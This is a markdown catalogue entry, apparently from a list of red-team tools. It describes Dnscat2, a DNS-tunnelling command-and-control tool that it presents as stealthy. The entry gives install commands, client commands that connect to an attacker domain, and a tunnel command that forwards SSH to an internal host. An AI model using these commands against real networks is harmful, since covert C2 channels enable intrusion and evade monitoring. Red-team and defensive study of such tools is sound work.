---
name: "Dnscat2"
url: "https://github.com/iagox86/dnscat2"
tagline: "C2 via DNS tunneling"
order: 1
added: 2022-12-30
---

A tool for establishing C2 connections via DNS, even if the attacker and victim machines are behind a firewall / network address translation (NAT).

The tool is designed to be stealthy and difficult to detect, as it uses legitimate DNS traffic to transmit data.

**Install: (Compile - Server)** 

```bash
git clone https://github.com/iagox86/dnscat2.git
cd dnscat2/server/
gem install bundler
bundle install
```

**Install: (Compile - Client)** 

```bash
git clone https://github.com/iagox86/dnscat2.git
cd dnscat2/client/
make
```

Full installation information can be found in the [Installation Section](https://github.com/iagox86/dnscat2#compiling).

**Usage: (Server)** 

```bash
# Establish the server
ruby ./dnscat2.rb DOMAIN.COM
```

**Usage: (Client)** 

```bash
# Establish the client with authoritative domain
./dnscat2 DOMAIN.COM

# Establish the client without authoritative domain
./dnscat2 --dns host=0.0.0.0,port=0000

# Ping the server from the client
./dnscat --ping DOMAIN.COM

# Ping the server from the client, with custom dns resolver ip
./dnscat --dns server=0.0.0.0,domain=DOMAIN.COM --ping
```

**Usage: (Tunnels)** 

```bash
# (After establishing the client) You can open a new tunnelled port
listen [lhost:]lport rhost:rport

# Forward ssh connections through the dnscat2 client to an internal device
listen 127.0.0.1:2222 10.10.10.10:22
```

Full usage information can be found in the [Usage Section](https://github.com/iagox86/dnscat2#usage). 

![image](https://user-images.githubusercontent.com/100603074/210116521-0ef905ec-cc14-4cdc-9831-46bbded8c6af.png)
